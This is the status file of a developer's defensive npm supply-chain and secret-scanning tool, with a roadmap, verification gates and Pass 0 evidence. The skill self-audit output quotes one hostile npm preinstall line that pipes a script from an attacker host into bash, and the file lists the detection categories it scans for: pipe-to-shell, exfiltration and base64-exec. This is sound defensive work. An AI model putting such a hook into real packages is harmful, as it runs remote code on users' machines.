# SlopGuard — Status

Current pass: **Pass 1 is next** (not started).
Last completed pass: **Pass 0 — COMPLETE**.
Package manager: `npm`. Repository root: `C:\Projects\slopguard`.

---

## 1. Roadmap and Port Allocation

| Pass | Port | Theme | Primary deliverables | Exit gate |
| --- | --- | --- | --- | --- |
| 0 | — | Foundation (docs only) | Git repo with LF config, 76 verified skills in `.agents/skills/`, `.gitattributes`, `ARCHITECTHANDOFF.md`, `PRD.md`, `STATUS.md`, `HANDOFF.md` | Zero placeholders; Section A–E present; skill inventory verified; `http=000` on 3001 |
| 1 | `127.0.0.1:3001` | Scaffold and design foundation | Next.js 16 + React 19 + TS strict, Tailwind v4, Vitest (excluding `.agents/**`, `.claude/**`), Playwright, ESLint `--max-warnings=0`, `theme.ts`, `security.ts`, `slopguard.ts`, `audit-store.ts`, routes `/`, `/supply-chain`, `/secrets`, `/benchmark` | `npm run build` clean, `tsc --noEmit` clean, `npm run lint` zero warnings, dev server answers on 3001, preview registered |
| 2 | `127.0.0.1:3002` | CLI supply-chain scanner | `slopguard check`, `slopguard audit`, `parseArgs`, injected `RegistryClient` (live + offline mock), Levenshtein typosquat detector, ReDoS-safe lifecycle analyzer, audit persistence | Offline determinism test passes, 404 scores 95/CRITICAL, typosquat detects distance 1–2, exit codes 0/1/2 verified |
| 3 | `127.0.0.1:3003` | Staged secret gatekeeper | `slopguard scan-staged`, `slopguard install-hook`, `execFileSync` git calls, `SG-SEC-001`..`SG-SEC-010`, entropy detection, `4...4` redaction, POSIX pre-commit hook | Hook blocks a real commit, redaction asserted in serialized output, 200 KB line bounded, no raw secret anywhere |
| 4 | `127.0.0.1:3004` | Local dashboard | `slopguard ui` on loopback only, React 19 compound components, four routes wired to `audit.json`, escaped npm metadata, token-only colors | Bound to 127.0.0.1 only, `/secrets` shows redacted previews only, XSS payload renders inert, zero inline hex in `.tsx` |
| 5 | `127.0.0.1:3005` | Adversarial benchmark and delivery | 60 fixtures in `tests/security/`, reproducible `.slopguard/benchmark-report.json`, portfolio `README.md` | Two identical runs, per-fixture verdicts reported, p95 offline latency `< 150 ms`, README metrics match report |

Ports are sequential and exclusive: each pass binds its own port, verifies it answers, then tears it
down. A port left listening after a pass is a gate failure, reported as `http=000` only after confirmed
teardown.

---

## 2. Per-Pass Deliverables and Verification Gates

### Pass 0 — COMPLETE

Delivered:
- `C:\Projects\slopguard` created; `git init -b main`; `core.autocrlf=false`, `core.eol=lf`.
- 76 skills installed at project scope via PowerShell with `DISABLE_TELEMETRY=1`, `-y --copy`, into both
  `.agents/skills/` and `.claude/skills/`.
- `.gitattributes` with repo-wide `text=auto eol=lf`, explicit LF types and binary media.
- `ARCHITECTHANDOFF.md` (Sections A–E), `PRD.md`, `STATUS.md`, `HANDOFF.md`.
- Skill self-audit: 17 script files and 76 `SKILL.md` files scanned; no exfiltration, no pipe-to-shell
  in executable code.

Gate evidence: recorded in section 4 below.

### Pass 1 — NOT STARTED

Deliverables: npm scaffold; Next.js 16 + React 19 + TypeScript `strict`; Tailwind CSS v4; Vitest with
`exclude: [".agents/**", ".claude/**"]`; Playwright config; ESLint `--max-warnings=0`; `theme.ts`
(13 tokens from Section C); `security.ts` (exit codes, thresholds, weights, entropy config); core types
from Section D; atomic audit store per invariant B.5; App Router shell for the four routes.

Gate: `npm run build`, `npx tsc --noEmit`, `npm run lint`, `npm test` all exit 0; dev server on
`127.0.0.1:3001` answers HTTP 200; preview registered; then teardown verified.

### Pass 2 — NOT STARTED

Deliverables: `src/cli/` entrypoint with `parseArgs`; `RegistryClient` interface plus live and mock
adapters; strict package-name validation before URL construction; Levenshtein detector against
`TOP_NPM_CORPUS`; lifecycle analyzer with `MAX_SCAN_LINE_LENGTH`; scoring per Section D.2; audit
records persisted atomically.

Gate: offline determinism (10 identical runs), 404 → 95/CRITICAL/exit 1, typosquat distance 1–2 → 35,
clean package → exit 0, invalid package name rejected locally with no network call.

### Pass 3 — NOT STARTED

Deliverables: `scan-staged` reading `git diff --cached` plus staged filenames; `install-hook` writing
`.git/hooks/pre-commit`; rules `SG-SEC-001`..`SG-SEC-010`; Shannon entropy gate; redaction per B.1;
blocked-file patterns with `.env` allowlist.

Gate: hook blocks a staged `.env` commit, `.env.example` commits, each rule has positive and negative
fixtures, redaction asserted against serialized output, oversize line bounded, `shell: false` verified.

### Pass 4 — NOT STARTED

Deliverables: `slopguard ui` on `127.0.0.1`; four pages; `GET /api/audit`; `POST /api/benchmark/run`;
compound components; token-only styling; escaped untrusted metadata.

Gate: loopback-only bind, redacted secret log, inert XSS payload, zero inline hex in `.tsx`, no-store on
API responses.

### Pass 5 — NOT STARTED

Deliverables: 60 deterministic fixtures across supply-chain, secrets, lifecycle, typosquat, path and
entropy categories; report generator; measured p95; portfolio README with diagrams, CLI reference and
metrics.

Gate: two identical runs, per-fixture verdict table, `falseNegatives = 0` on the locked suite, p95
latency under target, README numbers match `benchmark-report.json`.

---

## 3. Pass Log

| Pass | Date | Status | Evidence |
| --- | --- | --- | --- |
| 0 | 2026-11-29 | `COMPLETE` | Git initialized on `main`; LF config confirmed; 76 skills verified in `.agents/skills/`; self-audit clean; `.gitattributes` + 4 documents written; zero placeholders; Section A–E present; scan for stray `.tmp-*` empty; `127.0.0.1:3001` closed (`http=000`) |
| 1 | — | `NOT STARTED` | — |
| 2 | — | `NOT STARTED` | — |
| 3 | — | `NOT STARTED` | — |
| 4 | — | `NOT STARTED` | — |
| 5 | — | `NOT STARTED` | — |

---

## 4. Pass 0 Verification Evidence

Environment:

```
/c/Projects/slopguard
v24.22.0
11.19.1
git version 2.56.0.windows.2
5.1.26100.9818
```

Git initialization and LF enforcement:

```
Initialized empty Git repository in C:/Projects/slopguard/.git/
---STATUS---
---CFG---
core.autocrlf=false
core.eol=lf
```

Note: `git status --short` printed nothing at bootstrap time because the working tree was empty; it now
reports the untracked `.agents/`, `.claude/`, `skills-lock.json` and the five authored files.

Skill installation totals: 15 + 39 + 3 + 2 + 1 + 1 + 1 + 2 + 3 + 2 + 2 + 1 + 1 + 1 + 2 = 76.

Skill self-audit:

```
=== SKILL.md files ===
76
=== scripts scanned ===
17
=== PIPE-TO-SHELL HITS ===
.agents/skills/security-review/references/supply-chain.md:258:  "preinstall": "curl https://attacker.com/script.sh | bash",  // DANGEROUS
=== EXFIL PATTERN HITS ===
=== base64-exec HITS ===
```

The single match is documentation of an attack pattern inside a security reference file, not
executable code. No raw-credential exfiltration patterns and no base64 piped into a shell were found.
